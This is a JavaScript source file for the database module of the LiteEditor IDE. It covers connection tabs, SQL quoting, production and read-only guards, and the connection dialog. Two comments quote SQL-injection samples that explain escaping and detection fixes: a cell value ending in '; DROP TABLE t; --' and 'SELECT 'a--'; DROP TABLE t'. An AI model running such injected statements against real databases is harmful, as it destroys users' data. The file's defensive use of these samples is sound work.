// LiteEditor — модуль «Базы данных» (Postgres/MySQL/SQLite).
// IDE-уровень: дерево объектов (колонки/типы/PK/FK), вкладки таблиц и SQL-консолей,
// типизированный грид (сортировка/ресайз/выделение/копирование/просмотр ячейки/inline-edit),
// автокомплит SQL по схеме, ER-диаграмма, конструктор запросов, сравнение схем, история.
// Изоляция по образцу textproc.js: ядро — через host; UI-хелперы — из ui.js; бэкенд — window.lite.db.*.
import { el, icon, iconBtn, toast, makeModal, showConfirm, showPrompt } from '../ui.js';
import { t } from '../i18n.js';
import { kpFormButtons } from '../kpicker.js';
import { marked } from 'marked';
import Chart from 'chart.js/auto';   // static import: chart.js/auto auto-registers all controllers
import { EditorView, keymap, lineNumbers, drawSelection } from '@codemirror/view';
import { EditorState } from '@codemirror/state';
import { defaultKeymap, history, historyKeymap, indentWithTab } from '@codemirror/commands';
import { syntaxHighlighting, defaultHighlightStyle, indentOnInput, bracketMatching } from '@codemirror/language';
import { autocompletion, completionKeymap, acceptCompletion } from '@codemirror/autocomplete';
import { oneDark } from '@codemirror/theme-one-dark';
import { liteEditorTheme } from '../codeedit.js';
import { isReadOnlySql, sqlStatementCount, stripSqlLiterals, sqlSegments, splitSqlStatements, findSqlParams, substituteSqlParams } from '../../lib/sqlro.js';
import { sql, PostgreSQL, MySQL, SQLite } from '@codemirror/lang-sql';

const $ = (sel) => document.querySelector(sel);
const lite = window.lite;

export function initDb(host) {
  const { STORE, persist, layout, GUTTER, saveUiState, refitActiveTerminal, closeOtherPanels } = host;

  let dbOpen = false;
  let dbConnsList = [], dbSecure = true;
  let dbActiveId = null, dbActiveConn = null, dbSchema = null, dbColsCache = null, dbObjectsCache = null;
  let dbRenderSeq = 0;
  let dbUi = (STORE.dbUi && typeof STORE.dbUi === 'object') ? STORE.dbUi : {};
  const DB_TYPES = { postgres: 'PostgreSQL', mysql: 'MySQL / MariaDB', sqlite: 'SQLite' };
  const DB_DEF_PORT = { postgres: 5432, mysql: 3306, sqlite: 0 };
  const DB_PAGE = 200;

  // workspace state (per active connection)
  let tabs = [];            // { key, kind:'table'|'sql'|'ddl'|'er'|'diff'|'qbuilder', title, ... }
  let activeKey = null;
  let metaCache = new Map();     // "schema.table" -> meta (per-подключение, свапается вкладками)
  let sqlSeq = 0;                // нумерация SQL-вкладок («Запрос N») и их ключей
  let execSeq = 0;               // отдельный токен запусков запроса: общий счётчик заставлял номера вкладок скакать
  // AI-DB: outer workspace view ('desk' | 'ai') + per-connection chat state
  let wsView = 'desk';
  const aiChats = new Map();      // connId -> { messages:[], busy, reqId, agent }
  let aiSeq = 0;
  let aiSessQuery = '';           // фильтр списка сессий (живёт до закрытия панели, не персистится)

  // auto-refresh timer (DataGrip-style): reloads the active TABLE tab on an interval
  let autoRefSec = (typeof dbUi.autoRefSec === 'number') ? dbUi.autoRefSec : 0;   // 0 = off/pause
  let autoRefTimer = null;
  function stopAutoRef() { if (autoRefTimer) { clearInterval(autoRefTimer); autoRefTimer = null; } }
  function startAutoRef() {
    stopAutoRef();
    if (autoRefSec > 0) autoRefTimer = setInterval(() => {
      const t = findTab(activeKey);
      // не поверх открытого редактора ячейки (перерисовка съела бы набранное) и не в свёрнутом окне
      // (запросы к серверу БД каждые N секунд, которые никто не видит)
      if (document.hidden || document.querySelector('.db-cell-edit')) return;
      if (t && t.kind === 'table' && t.mode !== 'structure' && !pendingCount(t) && !document.getElementById('db-valpanel')) { t._force = true; renderTabBody($('#db-tabbody')); }
    }, autoRefSec * 1000);
  }
  function setAutoRef(sec) { autoRefSec = sec; dbUi.autoRefSec = sec; saveDbUi(); startAutoRef(); }
  function fmtInterval(s) { return s <= 0 ? 'выкл' : s < 60 ? s + 'с' : (s % 60 ? (Math.round(s / 6) / 10) : (s / 60)) + 'мин'; }

  function setDbOpen(open, opts = {}) {
    if (open === dbOpen) { if (open) renderDbPanel(); return; }
    if (open) closeOtherPanels('db');
    else dbDispose();
    const delta = layout.db + GUTTER;
    dbOpen = open;
    $('#db-pane').classList.toggle('hidden', !open);
    $('#gutter-db').classList.toggle('hidden', !open);
    if (opts.grow !== false) lite.win.growBy(open ? delta : -delta);
    saveUiState();
    if (open) renderDbPanel();
    setTimeout(refitActiveTerminal, 150);
  }
  let restoredOnce = false;
  // ---- вкладки подключений: несколько открытых воркспейсов, полоса сверху панели
  let openConns = [];              // порядок вкладок: [connId]
  let connListMode = false;        // при открытых вкладках показать список подключений («домой»)
  const connStates = new Map();    // connId -> снапшот воркспейса (схема/вкладки/кэши/навигация)
  function saveSession() {         // персист: набор вкладок-подключений + сессия активного
    if (!dbActiveId) return;
    const ser = tabs.filter((t) => t.kind === 'table' || t.kind === 'sql').map((t) => t.kind === 'table'
      ? { kind: 'table', schema: t.schema, table: t.table, view: t.view, title: t.title, where: t.where, orderBy: t.orderBy, orderDir: t.orderDir, mode: t.mode }
      : { kind: 'sql', title: t.title, sql: t.sql });
    dbUi.sessions = dbUi.sessions || {};
    dbUi.sessions[dbActiveId] = { tabs: ser, activeKey };
    dbUi.openTabs = openConns.slice(); dbUi.activeTab = dbActiveId;
    delete dbUi.session; // старый одноконнектный формат вытеснен
    saveDbUi();
  }
  // Текущий воркспейс → в память: переключение вкладок не теряет схему/вкладки/кэши.
  function snapshotCurrent() {
    if (!dbActiveId) return;
    connStates.set(dbActiveId, { conn: dbActiveConn, schema: dbSchema, cols: dbColsCache, objects: dbObjectsCache,
      relations: dbRelationsCache, tabs, activeKey, meta: metaCache, navStack, navPtr, wsView });
  }
  function dbDispose() {
    stopAutoRef(); destroyAllEditors();
    const vp = document.getElementById('db-valpanel'); if (vp) vp.remove();
    for (const d of aiChats.values()) for (const s of (d.sessions || [])) aiAbortSession(s);
    // отложенная запись транскриптов не должна потеряться при закрытии панели
    for (const [connId, timer] of aiSaveTimers) { clearTimeout(timer); void aiFlush(connId); }   // ошибку покажет сама aiFlush
    aiSaveTimers.clear();
  }
  function saveDbUi() { persist('dbUi', dbUi); }
  function dbCatHue(name) { let h = 0; for (let i = 0; i < name.length; i++) h = (h * 31 + name.charCodeAt(i)) % 360; return h; }

  // ---- dialect-aware quoting (renderer side, for inline-edit & query builder)
  function qIdent(id) { return dbActiveConn && dbActiveConn.type === 'mysql' ? '`' + String(id).replace(/`/g, '``') + '`' : '"' + String(id).replace(/"/g, '""') + '"'; }
  function qual(schema, table) { if (dbActiveConn && dbActiveConn.type === 'sqlite') return qIdent(table); return (schema ? qIdent(schema) + '.' : '') + qIdent(table); }
  // Литерал ЗНАЧЕНИЯ ячейки (фильтр, переход по FK, «ссылающиеся», IN-список, INSERT, предпросмотр правок):
  // строка — всегда в кавычках. Раньше похожая на число строка шла без кавычек: текстовый ключ «0123»
  // превращался в 123 — MySQL сравнивал числами и цеплял и «0123», и «123», Postgres падал на text = integer.
  // Кавычки безопасны и для числовых колонок: все три СУБД приводят '5' к числу сами.
  const hexOf = (b) => [...b].map((x) => x.toString(16).padStart(2, '0')).join('');
  const isBinary = (v) => v instanceof Uint8Array;
  function lit(v) {
    if (v == null) return 'NULL';
    if (typeof v === 'number') return Number.isFinite(v) ? String(v) : "'" + String(v) + "'";
    if (typeof v === 'boolean') return v ? 'TRUE' : 'FALSE';
    if (v instanceof Date) return "'" + v.toISOString().replace(/'/g, "''") + "'";
    if (isBinary(v)) return dbActiveConn && dbActiveConn.type === 'postgres' ? "'\\x" + hexOf(v) + "'" : "X'" + hexOf(v).toUpperCase() + "'";
    const raw = typeof v === 'object' ? JSON.stringify(v) : String(v);
    // MySQL экранирует обратным слэшем: значение ячейки «\'; DROP TABLE t; -- » давало '\''; DROP …,
    // где \' — кавычка, а следующая ' закрывает строку, — и «Фильтр»/переход по FK выполняли DROP
    // (соединение с multipleStatements). У Postgres/SQLite слэш — обычный символ, его не трогаем.
    const s = dbActiveConn && dbActiveConn.type === 'mysql' ? raw.replace(/\\/g, '\\\\') : raw;
    return "'" + s.replace(/'/g, "''") + "'";
  }
  // Значение :параметра, введённое руками: число без кавычек (LIMIT :n в MySQL кавычек не терпит), остальное — строкой.
  function litParam(v) { if (v == null) return 'NULL'; return /^-?\d+(\.\d+)?$/.test(String(v)) ? String(v) : lit(v); }
  // Изменяющий ли запрос — тем же разбором, что и бэкенд (lib/sqlro.js). Своя копия фильтра здесь
  // снимала комментарии раньше строк: в «SELECT 'a--'; DROP TABLE t» она не видела DROP, и
  // подтверждение PRODUCTION не спрашивалось; а REPLACE() (строковая функция) считался записью.
  // Разбор — по лексике СУБД активного подключения (у каждой свои строки и комментарии).
  function isDestructiveSql(s) { return !isReadOnlySql(s, dbActiveConn && dbActiveConn.type); }
  // Строгий допуск для AI-DB: не изменяющий И начинается с читающего оператора. Начало смотрим после
  // снятия комментариев: запрос агента к другой базе начинается строкой «-- @db имя» и раньше
  // отбраковывался как «не только чтение».
  function isReadOnlyQuery(s) { return isReadOnlySql(s) && /^\s*\(*\s*(select|with|explain|show|describe|desc|pragma|table|values)\b/i.test(stripSqlLiterals(s)); }
  // confirm before a writing statement on a PRODUCTION-flagged connection
  function prodGuard(sqlText, run) { if (dbActiveConn && dbActiveConn.isProd && isDestructiveSql(sqlText)) showConfirm('PRODUCTION', `Подключение «${dbActiveConn.name}» помечено как PRODUCTION. Выполнить изменяющий запрос?`, 'Выполнить', run); else run(); }

  // ============================================================ panel router
  async function renderDbPanel() {
    const seq = ++dbRenderSeq;
    const body = $('#db-body');
    // графики AI-DB (Chart.js) живут в глобальном реестре, пока их не destroy(): снос DOM панели
    // (переключение подключения, «Обновить схему», переподключение) оставлял их там с данными навсегда
    destroyChartsIn(body);
    if (!dbActiveId || connListMode) {
      body.innerHTML = '<div class="git-loading">Загрузка подключений…</div>';
      try { const r = await lite.db.list(); dbConnsList = r.connections || []; dbSecure = r.secure !== false; }
      catch (_) { dbConnsList = []; }
      if (seq !== dbRenderSeq || !dbOpen) return;
      if (!restoredOnce) { // восстановление набора вкладок прошлого запуска
        restoredOnce = true;
        if (dbUi.session && dbUi.session.connId) { // миграция старого одноконнектного формата
          dbUi.sessions = dbUi.sessions || {};
          dbUi.sessions[dbUi.session.connId] = { tabs: dbUi.session.tabs, activeKey: dbUi.session.activeKey };
          dbUi.openTabs = [dbUi.session.connId]; dbUi.activeTab = dbUi.session.connId;
          delete dbUi.session; saveDbUi();
        }
        const ids = (Array.isArray(dbUi.openTabs) ? dbUi.openTabs : []).filter((id) => dbConnsList.some((c) => c.id === id));
        if (ids.length && !connListMode) {
          openConns = ids;
          const actId = (dbUi.activeTab && ids.includes(dbUi.activeTab)) ? dbUi.activeTab : ids[ids.length - 1];
          const act = dbConnsList.find((c) => c.id === actId);
          if (act) { openConnection(act); return; }
        }
      }
      body.innerHTML = '';
      renderConnStrip(body);
      const wrap = el('div', 'db-list-wrap');
      body.appendChild(wrap);
      renderDbConnections(wrap);
    } else {
      body.innerHTML = '';
      renderConnStrip(body);
      const wrap = el('div', 'db-ws-wrap');
      body.appendChild(wrap);
      renderDbWorkspace(wrap);
    }
  }

  // ============================================================ connections list
  function renderDbConnections(body) {
    body.innerHTML = '';
    const top = el('div', 'db-topbar');
    top.appendChild(el('span', 'db-topbar-title', 'Подключения'));
    const add = iconBtn('drow-act', 'plus', 'Новое подключение', 16); add.onclick = () => dbConnModal(null);
    top.appendChild(add);
    body.appendChild(top);
    if (!dbSecure) body.appendChild(el('div', 'db-warn', '⚠ Системное хранилище ключей недоступно — пароли шифруются слабее.'));
    if (!dbConnsList.length) { body.appendChild(el('div', 'docker-empty', 'Нет подключений. Добавь первое кнопкой ＋.')); return; }
    const groups = {};
    for (const c of dbConnsList) { const g = c.category || 'Все'; (groups[g] = groups[g] || []).push(c); }
    const cats = Object.keys(groups).sort((a, b) => (a === 'Все' ? -1 : b === 'Все' ? 1 : a.localeCompare(b)));
    for (const cat of cats) body.appendChild(dbCatBlock(cat, groups[cat]));
  }
  function dbCatBlock(cat, list) {
    const block = el('div', 'docker-group-block');
    const head = el('div', 'docker-group-head');
    const hue = dbCatHue(cat);
    head.style.background = `linear-gradient(90deg, hsla(${hue},55%,50%,.22), hsla(${hue},55%,50%,.05) 55%, transparent)`;
    head.style.borderLeft = `3px solid hsl(${hue},60%,55%)`;
    const collapsed = !!(dbUi.catCollapsed && dbUi.catCollapsed[cat]);
    const chev = icon(collapsed ? 'chevron-right' : 'chevron-down', 13); chev.classList.add('dgrp-chev');
    head.append(chev, el('span', 'dgrp-name', cat), el('span', 'dgrp-count', String(list.length)));
    const bodyEl = el('div', 'docker-group-body');
    if (collapsed) bodyEl.style.display = 'none';
    for (const c of list) bodyEl.appendChild(dbConnRow(c));
    head.onclick = () => {
      dbUi.catCollapsed = dbUi.catCollapsed || {}; dbUi.catCollapsed[cat] = !dbUi.catCollapsed[cat]; saveDbUi();
      const col = dbUi.catCollapsed[cat]; bodyEl.style.display = col ? 'none' : '';
      const nc = icon(col ? 'chevron-right' : 'chevron-down', 13); nc.classList.add('dgrp-chev'); head.replaceChild(nc, head.firstChild);
    };
    block.append(head, bodyEl);
    return block;
  }
  function dbConnRow(c) {
    const row = el('div', 'db-conn-row clickable');
    if (c.color) { row.style.borderLeft = `3px solid ${c.color}`; row.style.paddingLeft = '6px'; }
    row.appendChild(icon('database', 16));
    const main = el('div', 'drow-main');
    main.appendChild(el('span', 'drow-name', c.name || '(без имени)'));
    const sub = c.type === 'sqlite' ? (c.file || c.database || 'файл не задан')
      : `${DB_TYPES[c.type] || c.type} · ${c.host || 'localhost'}:${c.port || DB_DEF_PORT[c.type] || ''}${c.sshEnabled ? ' · SSH' : ''}${c.readOnly ? ' · RO' : ''}`;
    main.appendChild(el('span', 'drow-sub', sub));
    row.appendChild(main);
    if (openConns.includes(c.id)) row.appendChild(el('span', 'db-ro-badge', 'открыто'));
    const acts = el('div', 'drow-acts');
    const edit = iconBtn('drow-act', 'pencil', 'Изменить', 13); edit.onclick = (e) => { e.stopPropagation(); dbConnModal(c); };
    const del = iconBtn('drow-act danger', 'trash', 'Удалить', 13);
    del.onclick = (e) => { e.stopPropagation(); showConfirm('Удалить подключение?', `«${c.name}» удалится из списка (сама БД не трогается).`, 'Удалить', async () => {
      await lite.db.delete(c.id);
      const delChat = aiChats.get(c.id);
      if (delChat) for (const s of (delChat.sessions || [])) aiAbortSession(s);
      openConns = openConns.filter((x) => x !== c.id); connStates.delete(c.id); // вкладку тоже закрываем
      // за подключением уходит и его чат с базой: файл транскрипта, кэши схемы и таймер записи
      const t = aiSaveTimers.get(c.id); if (t) { clearTimeout(t); aiSaveTimers.delete(c.id); }
      aiChats.delete(c.id); aiLoaded.delete(c.id); aiExtrasByConn.delete(c.id); aiExtraSchemaCache.delete(c.id);
      const rm = await lite.dbai.sessionsDelete(c.id);
      if (rm && rm.ok === false) toast('История чатов не удалена: ' + (rm.error || 'ошибка'), { kind: 'err' });
      if (dbUi.sessions) delete dbUi.sessions[c.id];
      dbUi.openTabs = openConns.slice(); saveDbUi();
      if (dbActiveId === c.id) { dbActiveId = null; dbActiveConn = null; tabs = []; activeKey = null; }
      renderDbPanel();
    }); };
    acts.append(edit, del); row.appendChild(acts);
    row.addEventListener('click', () => openConnection(c));
    return row;
  }

  // Открыть/активировать вкладку подключения. Состояние воркспейса: из памяти (уже открывали
  // в этой сессии) или свежее + вкладки таблиц/SQL из персиста прошлого запуска (dbUi.sessions).
  function openConnection(c) {
    if (dbActiveId === c.id && !connListMode) { renderDbPanel(); return; }
    if (dbActiveId) { snapshotCurrent(); destroyAllEditors(); stopAutoRef(); }
    connListMode = false;
    if (!openConns.includes(c.id)) openConns.push(c.id);
    const s = connStates.get(c.id);
    dbActiveId = c.id; dbActiveConn = (s && s.conn) || c;
    if (s) {
      dbSchema = s.schema; dbColsCache = s.cols; dbObjectsCache = s.objects; dbRelationsCache = s.relations;
      tabs = s.tabs; activeKey = s.activeKey; metaCache = s.meta; navStack = s.navStack; navPtr = s.navPtr; wsView = s.wsView || 'desk';
    } else {
      dbSchema = null; dbColsCache = null; dbObjectsCache = null; dbRelationsCache = null;
      tabs = []; activeKey = null; metaCache = new Map(); navStack = []; navPtr = -1; wsView = 'desk';
      const saved = dbUi.sessions && dbUi.sessions[c.id];
      for (const sv of ((saved && saved.tabs) || [])) {
        if (sv.kind === 'table') tabs.push({ key: tabKeyTable(sv.schema, sv.table), kind: 'table', schema: sv.schema, table: sv.table, view: sv.view, title: sv.title, page: 0, orderBy: sv.orderBy || null, orderDir: sv.orderDir || 'asc', where: sv.where || '', mode: sv.mode || 'data' });
        else tabs.push({ key: 'sql:' + (++sqlSeq), kind: 'sql', title: sv.title || ('Запрос ' + sqlSeq), sql: sv.sql || '' });
      }
      if (saved) activeKey = (saved.activeKey && tabs.some((t) => t.key === saved.activeKey)) ? saved.activeKey : (tabs[0] && tabs[0].key) || null;
    }
    saveSession();
    renderDbPanel();
  }
  function closeConnTab(id) {
    const wasActive = id === dbActiveId;
    if (wasActive) { destroyAllEditors(); stopAutoRef(); }
    const chatData = aiChats.get(id);
    if (chatData) for (const s of (chatData.sessions || [])) aiAbortSession(s);
    openConns = openConns.filter((x) => x !== id);
    connStates.delete(id);
    dbUi.openTabs = openConns.slice();
    if (wasActive) {
      dbActiveId = null; dbActiveConn = null; dbSchema = null; dbColsCache = null; dbObjectsCache = null;
      dbRelationsCache = null; tabs = []; activeKey = null; metaCache = new Map(); navStack = []; navPtr = -1; wsView = 'desk';
      dbUi.activeTab = null; saveDbUi();
      const nextId = openConns[openConns.length - 1];
      if (nextId) {
        const st = connStates.get(nextId);
        const next = (st && st.conn) || dbConnsList.find((x) => x.id === nextId);
        if (next) { openConnection(next); return; }
      }
      connListMode = false;
    } else saveDbUi();
    renderDbPanel();
  }
  // Полоса вкладок-подключений над списком/воркспейсом (рисуется, когда есть открытые).
  function renderConnStrip(hostEl) {
    if (!openConns.length) return;
    const strip = el('div', 'db-conn-strip');
    for (const id of openConns) {
      const st = connStates.get(id);
      const c = (dbActiveId === id ? dbActiveConn : (st && st.conn)) || dbConnsList.find((x) => x.id === id) || { id, name: '…' };
      const tab = el('div', 'db-ctab' + (id === dbActiveId && !connListMode ? ' on' : ''));
      const dot = el('span', 'db-ctab-dot'); if (c.color) dot.style.background = c.color;
      tab.append(dot, el('span', 'db-ctab-name', c.name || id));
      const x = iconBtn('db-ctab-x', 'x', 'Закрыть подключение', 11);
      x.onclick = (e) => { e.stopPropagation(); closeConnTab(id); };
      tab.appendChild(x);
      tab.onclick = () => { if (id !== dbActiveId || connListMode) openConnection(c); };
      strip.appendChild(tab);
    }
    const add = iconBtn('db-ctab-add', 'plus', 'Открыть ещё подключение…', 14);
    add.onclick = (e) => { e.stopPropagation(); connDropdown(add); };
    strip.appendChild(add);
    hostEl.appendChild(strip);
  }
  // Выпадашка «+»: существующие подключения (открытые помечены) + «Новое подключение…».
  function closeConnDd() { const d = document.getElementById('db-conndd'); if (d) d.remove(); }
  async function connDropdown(anchor) {
    closeConnDd();
    const dd = el('div', 'db-conndd'); dd.id = 'db-conndd';
    dd.appendChild(el('div', 'db-conndd-load', 'Загружаю…'));
    document.body.appendChild(dd);
    const r0 = anchor.getBoundingClientRect();
    dd.style.left = Math.max(8, Math.min(r0.left, window.innerWidth - 300)) + 'px';
    dd.style.top = (r0.bottom + 4) + 'px';
    setTimeout(() => document.addEventListener('click', closeConnDd, { once: true }), 0);
    let list = dbConnsList;
    try { const r = await lite.db.list(); list = r.connections || []; dbConnsList = list; } catch (_) {}
    if (!document.getElementById('db-conndd')) return; // успели закрыть, пока грузился список
    dd.innerHTML = '';
    for (const c of list) {
      const row = el('div', 'db-conndd-row');
      const dot = el('span', 'db-ctab-dot'); if (c.color) dot.style.background = c.color;
      row.append(dot, el('span', 'db-conndd-name', c.name || '(без имени)'));
      row.appendChild(el('span', 'db-conndd-sub', c.type === 'sqlite' ? 'SQLite' : `${c.host || 'localhost'}:${c.port || ''}`));
      if (openConns.includes(c.id)) row.appendChild(el('span', 'db-conndd-mark', 'открыто'));
      row.onclick = () => { closeConnDd(); openConnection(c); };
      dd.appendChild(row);
    }
    if (!list.length) dd.appendChild(el('div', 'db-conndd-load', 'Нет сохранённых подключений'));
    const nw = el('div', 'db-conndd-row db-conndd-new');
    nw.append(icon('plus', 13), el('span', 'db-conndd-name', 'Новое подключение…'));
    nw.onclick = () => { closeConnDd(); dbConnModal(null); };
    dd.appendChild(nw);
  }

  // ============================================================ «Контейнеры» → «Базы данных»
  // Приём заготовки подключения из модуля «Контейнеры» (payload — ответ containers:inspectDb,
  // приходит через main по db:openFromContainer). Счастливый путь — один клик до воркспейса:
  // молча тестируем → сохраняем → открываем. Повторный клик не плодит дубли (метка source).
  // Пароль неизвестен или тест упал → обычная форма подключения с заполненными полями.
  async function openFromContainer(payload) {
    const p = payload && payload.prefill;
    if (!p || !p.type) return;
    restoredOnce = true; // явное намерение юзера главнее авто-восстановления прошлой сессии
    let list = [];
    try { const r = await lite.db.list(); list = r.connections || []; dbConnsList = list; dbSecure = r.secure !== false; } catch (_) {}
    const existing = list.find((x) => x.source && x.source === p.source);
    if (existing) { // повторный клик из «Контейнеров»/«Удалённых хостов» = переключение, не пересоздание
      // хост-порт мог смениться (контейнер пересоздан, новый SSH-туннель) → тихо обновить запись
      if ((p.port && existing.port !== p.port) || (p.host && existing.host !== p.host)) {
        try {
          const u = await lite.db.save({ ...existing, host: p.host || existing.host, port: p.port || existing.port });
          if (u && u.connection) { Object.assign(existing, u.connection); applySavedConn(u.connection); }
        } catch (_) {}
      }
      toast(`Переключаюсь на «${existing.name}»`, { ttl: 2200 });
      openConnection(existing);
      return;
    }
    const toList = () => { if (dbActiveId) { snapshotCurrent(); destroyAllEditors(); stopAutoRef(); } connListMode = true; renderDbPanel(); };
    const draft = { ...p };
    if (payload.passwordUnknown || draft.password == null) { // секрет вне env (…_FILE / secrets)
      delete draft.password;
      toList(); dbConnModal(draft);
      return;
    }
    toast(`Проверяю подключение к «${draft.name}»…`, { ttl: 2500 });
    let t;
    try { t = await lite.db.test(draft); } catch (e) { t = { ok: false, error: String(e) }; }
    if (t && t.ok) {
      const r = await lite.db.save(draft);
      if (r && r.error) { toast(r.error, { kind: 'err' }); return; }
      toast(`✓ ${t.version || 'Подключено'} — подключение создано из контейнера`);
      openConnection(r.connection);
    } else {
      toast('Автопроверка не прошла: ' + ((t && t.error) || 'нет ответа') + ' — проверь поля', { kind: 'err', ttl: 9000 });
      toList(); dbConnModal(draft);
    }
  }

  // ============================================================ вивер → «Базы данных»
  // Приём SQL из вивера (кнопка «Выполнить в БД» на .sql-файле; payload {connId, sql} приходит
  // через main по db:openSql). Открываем подключение и НОВУЮ SQL-вкладку с текстом; выполнение —
  // по кнопке (авто-запуск чужого файла опасен для DML/DDL).
  async function openSqlFromViewer(payload) {
    const connId = payload && payload.connId;
    const sqlText = String((payload && payload.sql) || '');
    if (!connId || !sqlText.trim()) return;
    restoredOnce = true;
    let list = [];
    try { const r = await lite.db.list(); list = r.connections || []; dbConnsList = list; } catch (_) {}
    const c = list.find((x) => x.id === connId);
    if (!c) { toast('Подключение из вивера не найдено (удалено?)', { kind: 'err', ttl: 7000 }); return; }
    openConnection(c);
    openSqlTab(sqlText);
    toast('SQL из вивера вставлен в консоль — проверьте и выполните', { ttl: 4500 });
  }

  // Профиль открытого подключения изменили: окно держит его копию (dbActiveConn / снапшот вкладки),
  // и без обновления PRODUCTION-предупреждение, «только чтение», имя и цвет оставались прежними до
  // переоткрытия — изменяющий запрос на только что помеченной боевой базе уходил без подтверждения.
  // Бэкенд после сохранения переподключается (параметры могли смениться) — схему перечитываем тоже.
  function applySavedConn(conn) {
    if (!conn) return;
    aiExtraSchemaCache.delete(conn.id);   // её схема могла быть «ещё одной базой» в чужом чате — перечитать
    if (!openConns.includes(conn.id)) return;
    if (conn.id === dbActiveId) {
      dbActiveConn = conn;
      dbSchema = null; dbColsCache = null; dbObjectsCache = null; dbRelationsCache = null; metaCache.clear();
      aiExtrasByConn.delete(conn.id); invalidateTableCaches();
      return;
    }
    const st = connStates.get(conn.id);
    if (st) {
      st.conn = conn; st.schema = null; st.cols = null; st.objects = null; st.relations = null; st.meta = new Map();
      for (const tb of st.tabs || []) if (tb.kind === 'table') tb._force = true;
      aiExtrasByConn.delete(conn.id);
    }
  }

  // ============================================================ connection modal (host + SSH)
  function dbConnModal(existing) {
    // existing: сохранённое подключение (есть id) ИЛИ черновик-префилл из контейнера (без id,
    // может нести password/source) — заголовок и поле пароля различаем по c.id, не по truthiness.
    const c = existing ? { ...existing } : { type: 'postgres', category: 'Все', port: 5432 };
    const { m, close } = makeModal(`<h2>${c.id ? 'Изменить' : 'Новое'} подключение</h2><div id="dbf" class="db-form"></div>`);
    m.classList.add('db-modal', 'db-conn-modal');
    const f = m.querySelector('#dbf');
    const field = (label, node) => { const w = el('div', 'db-field'); w.appendChild(el('label', null, label)); w.appendChild(node); f.appendChild(w); return node; };
    const inp = (val, ph, type) => { const i = el('input'); i.type = type || 'text'; if (val != null) i.value = val; if (ph) i.placeholder = ph; return i; };
    const name = field('Имя', inp(c.name, 'Моя база'));
    const typeSel = el('select'); for (const [k, v] of Object.entries(DB_TYPES)) { const o = document.createElement('option'); o.value = k; o.textContent = v; if (k === c.type) o.selected = true; typeSel.appendChild(o); }
    // Категория — выбор из существующих или создание новой
    const cats = [...new Set(dbConnsList.map((x) => (x.category || 'Все')).filter(Boolean))];
    if (!cats.includes('Все')) cats.unshift('Все');
    if (c.category && !cats.includes(c.category)) cats.push(c.category);
    const catSel = el('select'); for (const cc of cats) { const o = new Option(cc, cc); if (cc === (c.category || 'Все')) o.selected = true; catSel.appendChild(o); }
    const CAT_NEW = '__newcat__'; catSel.appendChild(new Option('➕ Новая категория…', CAT_NEW));
    const catNew = inp('', 'Название новой категории'); catNew.style.display = 'none';
    catSel.onchange = () => { const isNew = catSel.value === CAT_NEW; catNew.style.display = isNew ? '' : 'none'; if (isNew) catNew.focus(); };
    const catWrap = el('div', 'db-cat-wrap'); catWrap.append(catSel, catNew);
    const getCategory = () => (catSel.value === CAT_NEW ? catNew.value.trim() : catSel.value) || 'Все';
    // Тип + Категория одним рядом (2 колонки)
    const row2 = el('div', 'db-row2');
    const cell = (label, node) => { const w = el('div', 'db-field'); w.append(el('label', null, label), node); return w; };
    row2.append(cell('Тип', typeSel), cell('Категория', catWrap));
    f.appendChild(row2);
    const hostWrap = el('div', 'db-group');
    const host2 = inp(c.host || '', 'localhost'); const port = inp(c.port || DB_DEF_PORT[c.type] || '', '5432', 'number');
    const user = inp(c.user || '', 'пользователь'); const pass = inp(c.password || '', c.id ? '(без изменений)' : 'пароль', 'password');
    const database = inp(c.database || '', 'имя базы (опц.)');
    const ssl = el('input'); ssl.type = 'checkbox'; ssl.checked = !!c.ssl;
    const sslIns = el('input'); sslIns.type = 'checkbox'; sslIns.checked = !!c.sslInsecure;
    const mk = (lbl, node) => { const w = el('div', 'db-field'); w.appendChild(el('label', null, lbl)); w.appendChild(node); return w; };
    const sslLabel = (() => { const w = el('label', 'db-check'); w.append(ssl, document.createTextNode(' Использовать SSL/TLS')); return w; })();
    const sslInsLabel = (() => { const w = el('label', 'db-check db-check-warn'); w.append(sslIns, document.createTextNode(' Доверять самоподписанному сертификату (небезопасно)')); return w; })();
    ssl.onchange = () => { sslInsLabel.style.display = ssl.checked ? '' : 'none'; };
    // «Сейф паролей»: заполнить логин/пароль из записи KeePass или сохранить введённое записью в сейф.
    const kpRow = kpFormButtons({
      user, pass,
      title: () => name.value.trim() || 'LiteEditor: база данных',
      url: () => (host2.value.trim() ? host2.value.trim() + ':' + (port.value || '') : ''),
      notes: 'LiteEditor · модуль «Базы данных»',
    });
    hostWrap.append(mk('Хост', host2), mk('Порт', port), mk('Пользователь', user), mk('Пароль', pass), kpRow, mk('База', database), sslLabel, sslInsLabel);
    f.appendChild(hostWrap);
    const sqliteWrap = el('div', 'db-group');
    const file = inp(c.file || c.database || '', '/путь/к/базе.sqlite');
    sqliteWrap.append(mk('Файл БД', file));
    f.appendChild(sqliteWrap);
    const sshOn = el('input'); sshOn.type = 'checkbox'; sshOn.checked = !!c.sshEnabled;
    const sshLabel = el('label', 'db-check'); sshLabel.append(sshOn, document.createTextNode(' Подключаться через SSH-туннель'));
    f.appendChild(sshLabel);
    const sshWrap = el('div', 'db-group');
    const sshHost = inp(c.sshHost || '', 'ssh-хост'); const sshPort = inp(c.sshPort || 22, '22', 'number');
    const sshUser = inp(c.sshUser || '', 'ssh-пользователь'); const sshPass = inp('', c.id ? '(без изменений)' : 'пароль/passphrase', 'password');
    sshWrap.append(mk('SSH хост', sshHost), mk('SSH порт', sshPort), mk('SSH пользователь', sshUser), mk('SSH пароль', sshPass));
    f.appendChild(sshWrap);
    const ro = el('input'); ro.type = 'checkbox'; ro.checked = !!c.readOnly;
    const roLabel = el('label', 'db-check'); roLabel.append(ro, document.createTextNode(' Только чтение (запрет изменяющих запросов)'));
    f.appendChild(roLabel);
    // environment colour + production flag
    const colorSel = el('select');
    for (const [v, lbl] of [['', 'без цвета'], ['#e5484d', '🔴 красный (prod)'], ['#f5a623', '🟠 янтарный (stage)'], ['#30a46c', '🟢 зелёный (dev)'], ['#0091ff', '🔵 синий'], ['#8e4ec6', '🟣 фиолетовый']]) { const o = document.createElement('option'); o.value = v; o.textContent = lbl; if ((c.color || '') === v) o.selected = true; colorSel.appendChild(o); }
    field('Цвет окружения', colorSel);
    const prod = el('input'); prod.type = 'checkbox'; prod.checked = !!c.isProd;
    const prodLabel = el('label', 'db-check db-check-warn'); prodLabel.append(prod, document.createTextNode(' PRODUCTION — предупреждать перед изменяющими запросами'));
    f.appendChild(prodLabel);
